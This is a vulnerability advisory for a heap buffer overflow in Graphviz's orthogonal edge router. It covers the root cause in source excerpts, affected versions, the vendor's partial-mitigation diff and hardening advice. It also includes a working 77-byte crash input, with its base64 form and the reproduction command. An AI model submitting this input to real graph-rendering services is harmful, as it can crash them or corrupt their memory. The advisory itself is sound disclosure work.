# Graphviz: Heap Buffer Overflow in `make_new_monotone_poly()` via Invalid Trapezoids

- **Advisory ID:** MCSAID-2025-037
- **CVE ID:** [CVE-2025-71501](https://www.cve.org/CVERecord?id=CVE-2025-71501)
- **Reported:** 2025-10-29
- **Published:** 2026-12-22
- **Severity:** High (CVSS 7.8 – CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H)
- **CVSS 4.0:** 8.5 (CVSS:4.0/AV:L/AC:L/AT:N/PR:N/UI:P/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N)
- **Vulnerability type:** Heap out-of-bounds write leading to denial of service and potential memory corruption
- **Current state:** Partial mitigation released by vendor in Graphviz 16.1.0; no complete fix available, upstream issue still open
- **Exploitation:** Easy, not seen in the wild
- **Software:** [Graphviz](https://gitlab.com/graphviz/graphviz)
- **CWE:** [CWE-787: Out-of-bounds Write](https://cwe.mitre.org/data/definitions/787.html)
- **Discovered by:** Vlatko Kosturjak of Marlink Cyber

---

## Summary

Graphviz through 16.1.3 contains a heap buffer overflow in the orthogonal edge router (`splines=ortho`). The router decomposes the free space between nodes into trapezoids and then into monotone polygons. For degenerate geometry, `add_segment()` (`lib/ortho/trapezoid.c`) can run into a state that its authors considered impossible, a trapezoid without any valid lower neighbour. Affected versions only print `add_segment: error` and continue with an inconsistent trapezoid structure. The polygon partitioning that follows creates more chain elements than its heap-allocated chain table can hold, and `make_new_monotone_poly()` (`lib/ortho/partition.c`) writes behind the end of the table.

A 77-byte DOT file with `splines=ortho` and an extremely large node `height` triggers the overflow. Graphviz 16.1.0 added a mitigation that aborts orthogonal routing when the invalid trapezoid is detected, but the upstream issue remains open and the CVE record lists all versions through 16.1.3 as affected.

---

## Affected Versions

| Version | Status |
|---------|--------|
| Graphviz < 16.1.0 | Vulnerable |
| git master at commit `730974fb9ac4` (tested) | Vulnerable |
| Graphviz 16.1.0 – 16.1.3 | Partially mitigated; still listed as affected in the CVE record |

The CVE record lists all Graphviz versions up to and including 16.1.3 as affected. Graphviz 16.1.0 changed `add_segment()` to fail when it constructs an invalid trapezoid; the changelog states that such graphs "no longer cause Graphviz crashes on non-Windows platforms", and the commit message notes that the upstream test case still fails on Windows/MinGW builds with reported heap corruption, for reasons not yet understood. The upstream issue [#2784](https://gitlab.com/graphviz/graphviz/-/issues/2784) is still open at the time of writing. We have not re-tested 16.1.x releases ourselves.

---

## Impact

An attacker who can get a crafted DOT file processed with orthogonal edge routing can cause 4-byte writes behind a heap-allocated table in the router. The values written are vertex indexes computed by the partitioning algorithm. The practical consequences are a crash (denial of service) or heap memory corruption, with potential impact on integrity and confidentiality. Code execution has not been demonstrated.

---

## Exploitation

Exploitation requires that a victim, or an automated service, lays out an attacker-supplied graph with the `dot` layout engine (the default engine of the `dot` command). No special command-line options, privileges or configuration are needed. The graph itself selects the orthogonal router with the `splines=ortho` attribute. The reproducer is 77 bytes long.

Typical exposure points are services and tools that render user-supplied DOT: documentation generators, wiki and issue-tracker plugins, CI pipelines, diagram-as-code tooling and any application that calls `gvLayout()`/`gvLayoutJobs()` from `libgvc` on untrusted input. We are not aware of exploitation in the wild.

---

## Details

### Root cause

While inserting a segment into the trapezoid structure, `add_segment()` handles the case of a trapezoid with no valid lower neighbours as an error that "cannot arise". Before 16.1.0 the function returned `void`; it reported the condition on standard error and left the loop, and the caller continued with whatever had been built so far:

`lib/ortho/trapezoid.c` ([Graphviz 15.1.1, lines 617–623](https://gitlab.com/graphviz/graphviz/-/blob/15.1.1/lib/ortho/trapezoid.c#L617-L623)):

```c
      /* error */

      if (!is_valid_trap(LIST_GET(tr, t).d0) &&
          !is_valid_trap(LIST_GET(tr, t).d1)) { // case cannot arise
          fprintf(stderr, "add_segment: error\n");
          break;
        }
```

The reproducer reaches this branch twice (`add_segment: error` is printed two times). The trapezoid list handed to the next stage is then not a valid trapezoidation of the input.

`monotonate_trapezoids()` sizes its chain table by the number of trapezoids:

`lib/ortho/partition.c` ([Graphviz 16.1.3, lines 591–593](https://gitlab.com/graphviz/graphviz/-/blob/16.1.3/lib/ortho/partition.c#L591-L593)):

```c
  // Table to hold all the monotone polygons. Each monotone polygon is a
  // circularly linked list
  monchain_t *const mchain = gv_calloc(LIST_SIZE(tr), sizeof(monchain_t));
```

and `make_new_monotone_poly()` takes two new elements of that table for every diagonal it adds, without checking the table size:

`lib/ortho/partition.c` ([Graphviz 16.1.3, lines 242–249](https://gitlab.com/graphviz/graphviz/-/blob/16.1.3/lib/ortho/partition.c#L242-L249)):

```c
  /* At this stage, we have got the positions of v0 and v1 in the */
  /* desired chain. Now modify the linked lists */

  const size_t i = new_chain_element(); // for the new list
  const size_t j = new_chain_element();

  chain[i].vnum = v0;
  chain[j].vnum = v1;
```

`new_chain_element()` only increments a global index. With the inconsistent trapezoid structure produced after the error, the recursive traversal in `traverse_polygon()` adds more diagonals than the table has room for, and the stores to `chain[...]` go behind the end of the allocation.

### Proof of Concept

The issue was found by fuzzing the `dot` layout engine. The minimized crashing input (`crash_47.dot`, reported in [#2784](https://gitlab.com/graphviz/graphviz/-/issues/2784)):

```dot
graph{00splines="ortho"0e[0=""]2[0=""height="30000000000000000"]1[0=0]6[0=0]}
```

The exact bytes of the input can be recreated from the base64 encoding attached to the report:

```bash
base64 -d > crash_47.dot <<'EOF'
Z3JhcGh7MDBzcGxpbmVzPSJvcnRobyIwZVswPSIiXTJbMD0iImhlaWdodD0iMzAwMDAwMDAwMDAw
MDAwMDAiXTFbMD0wXTZbMD0wXX0=
EOF
```

Command used to reproduce (ASan build of `dot`):

```bash
ASAN_OPTIONS='abort_on_error=1:symbolize=1:detect_leaks=0' LSAN_OPTIONS='detect_leaks=0' /htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static -Kdot -Tdot /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_47.dot
```

### ASan output

The out-of-bounds write follows the two `add_segment: error` messages:

```
Warning: syntax ambiguity - badly delimited number '00s' in line 1 of /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_47.dot splits into two tokens
Warning: syntax ambiguity - badly delimited number '0e' in line 1 of /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_47.dot splits into two tokens
add_segment: error
add_segment: error
=================================================================
==2019462==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x51a000011f10 at pc 0x61e69337b9d7 bp 0x7ffcfcba8f80 sp 0x7ffcfcba8f70
WRITE of size 4 at 0x51a000011f10 thread T0
    #0 0x61e69337b9d6 in make_new_monotone_poly /htp/graphviz/graphviz-git/lib/ortho/partition.c:281
    #1 0x61e69337d5b0 in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:472
    #2 0x61e69337cf4e in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:429
    #3 0x61e69337dc99 in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:519
    #4 0x61e69337e9b7 in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:572
    #5 0x61e69337e73e in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:566
    #6 0x61e69337e9b7 in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:572
    #7 0x61e69337d6f8 in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:476
    #8 0x61e69337e9b7 in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:572
    #9 0x61e69337c960 in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:394
    #10 0x61e69337ea08 in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:573
    #11 0x61e69337ea08 in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:573
    #12 0x61e69337c54b in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:373
    #13 0x61e69337decd in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:513
    #14 0x61e69337cf4e in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:429
    #15 0x61e69337dc99 in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:519
    #16 0x61e69337efa6 in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:406
    #17 0x61e69337fc4c in monotonate_trapezoids /htp/graphviz/graphviz-git/lib/ortho/partition.c:618
    #18 0x61e6933807c0 in partition /htp/graphviz/graphviz-git/lib/ortho/partition.c:699
    #19 0x61e693377b5d in mkMaze /htp/graphviz/graphviz-git/lib/ortho/maze.c:488
    #20 0x61e69334e35e in orthoEdges /htp/graphviz/graphviz-git/lib/ortho/ortho.c:1228
    #21 0x61e69315d555 in dot_splines_ /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:261
    #22 0x61e693170e73 in dot_splines /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:485
    #23 0x61e693150884 in dotLayout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:327
    #24 0x61e693151896 in doDot /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:449
    #25 0x61e693151896 in dot_layout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:513
    #26 0x61e693285408 in gvLayoutJobs /htp/graphviz/graphviz-git/lib/gvc/gvlayout.c:84
    #27 0x61e69314e834 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:72
    #28 0x79add162a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #29 0x79add162a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #30 0x61e69314e604 in _start (/htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static+0xca604) (BuildId: 5c82ba8b3599aa975efddde03f8b07d16c52fede)

0x51a000011f10 is located 0 bytes after 1168-byte region [0x51a000011a80,0x51a000011f10)
allocated by thread T0 here:
    #0 0x79add24fd340 in calloc ../../../../src/libsanitizer/asan/asan_malloc_linux.cpp:77
    #1 0x61e69337f1f7 in gv_calloc ../../lib/util/alloc.h:36
    #2 0x61e69337f1f7 in monotonate_trapezoids /htp/graphviz/graphviz-git/lib/ortho/partition.c:587
    #3 0x61e6933807c0 in partition /htp/graphviz/graphviz-git/lib/ortho/partition.c:699
    #4 0x61e693377b5d in mkMaze /htp/graphviz/graphviz-git/lib/ortho/maze.c:488
    #5 0x61e69334e35e in orthoEdges /htp/graphviz/graphviz-git/lib/ortho/ortho.c:1228
    #6 0x61e69315d555 in dot_splines_ /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:261
    #7 0x61e693170e73 in dot_splines /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:485
    #8 0x61e693150884 in dotLayout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:327
    #9 0x61e693151896 in doDot /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:449
    #10 0x61e693151896 in dot_layout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:513
    #11 0x61e693285408 in gvLayoutJobs /htp/graphviz/graphviz-git/lib/gvc/gvlayout.c:84
    #12 0x61e69314e834 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:72
    #13 0x79add162a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #14 0x79add162a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #15 0x61e69314e604 in _start (/htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static+0xca604) (BuildId: 5c82ba8b3599aa975efddde03f8b07d16c52fede)

SUMMARY: AddressSanitizer: heap-buffer-overflow /htp/graphviz/graphviz-git/lib/ortho/partition.c:281 in make_new_monotone_poly
==2019462==ABORTING
```

The 1168-byte region was allocated in `monotonate_trapezoids()`; its size is consistent with the table of monotone chain elements. The 4-byte write is located directly behind it.

Build and test platform: Ubuntu 24.04.3, Graphviz git master (commit `730974fb9ac4`), `dot_static` built with `-fsanitize=address`. Line numbers in the sanitizer output refer to that commit and can differ from the release source excerpts shown above.

---

## Mitigations

No complete fix is available at the time of writing. Graphviz 16.1.0 contains a partial mitigation: `add_segment()` now returns an error when it would construct an invalid trapezoid, and orthogonal routing is abandoned for that graph instead of being continued on inconsistent data.

```diff
--- a/lib/ortho/trapezoid.c
+++ b/lib/ortho/trapezoid.c
@@ -616,12 +616,10 @@ static int add_segment(int segnum, segment_t *seg, traps_t *tr, qnodes_t *qs) {
       const size_t t_sav = t;
       const size_t tn_sav = tn;
 
-      /* error */
-
       if (!is_valid_trap(LIST_GET(tr, t).d0) &&
-          !is_valid_trap(LIST_GET(tr, t).d1)) { // case cannot arise
-	  fprintf(stderr, "add_segment: error\n");
-	  break;
+          !is_valid_trap(LIST_GET(tr, t).d1)) { // error
+	  fprintf(stderr, "trapezoid segment construction failed\n");
+	  return -1;
 	}
 
       /* only one trapezoid below. partition t into two and make the */
```

The 16.1.0 changelog lists it as: "Graphs that induce invalid trapezoids during ortho routing no longer cause Graphviz crashes on non-Windows platforms. These scenarios now exit with failure gracefully. #2784". The commit references the issue without closing it.

- Upstream mitigation (partial): [`3c01aaeb4240`](https://gitlab.com/graphviz/graphviz/-/commit/3c01aaeb4240e20207752edbbd8aa0059e6f898a) – ortho add_segment: exit with failure when constructing an invalid trapezoid
- Included in [Graphviz 16.1.0](https://gitlab.com/graphviz/graphviz/-/releases/16.1.0) (2026-09-03) and later; according to the upstream changelog it is effective on non-Windows platforms only

---

## Recommendations

- Upgrade to Graphviz 16.1.0 or later (preferably the latest release, 16.1.3) to obtain the partial mitigation, and follow upstream issue #2784 for a complete fix.
- Treat `splines=ortho` as unsafe for untrusted input: services that render untrusted graphs should reject or override this attribute, in particular on Windows builds.
- Do not run unpatched versions of `dot` (or applications embedding `libgvc`) on DOT files from untrusted sources.
- Where untrusted graphs must be rendered (web services, documentation and CI pipelines, wiki or chat integrations), run the layout in a separate, sandboxed and resource-limited process so that a crash or memory corruption cannot affect the calling application.

---

## Timeline

- 2025-10-29 – Vulnerability reported to the Graphviz maintainers (GitLab issue #2784)
- 2026-08-20 – Partial mitigation committed upstream (`3c01aaeb`)
- 2026-09-03 – Graphviz 16.1.0 released with the partial mitigation
- 2026-12-17 – CVE-2025-71501 published (CNA: VulnCheck)
- 2026-12-22 – Public advisory released

---

## References

- GitLab issue: [#2784 – AddressSanitizer: heap-buffer-overflow lib/ortho/partition.c:281 in make_new_monotone_poly](https://gitlab.com/graphviz/graphviz/-/issues/2784)
- Upstream mitigation (partial): [ortho add_segment: exit with failure when constructing an invalid trapezoid](https://gitlab.com/graphviz/graphviz/-/commit/3c01aaeb4240e20207752edbbd8aa0059e6f898a)
- CVE record: [CVE-2025-71501](https://www.cve.org/CVERecord?id=CVE-2025-71501)
- VulnCheck advisory: [Graphviz through 16.1.3 Heap-based Buffer Overflow via make_new_monotone_poly](https://www.vulncheck.com/advisories/graphviz-through-16.1.3-heap-based-buffer-overflow-via-make-new-monotone-poly)
- Marlink Cyber Security Advisory: [MCSAID-2025-037](https://github.com/marlinkcyber/advisories/blob/main/advisories/MCSAID-2025-037-graphviz-heap-buffer-overflow-make-new-monotone-poly-invalid-trapezoids.md)
- Software: [Graphviz](https://gitlab.com/graphviz/graphviz)
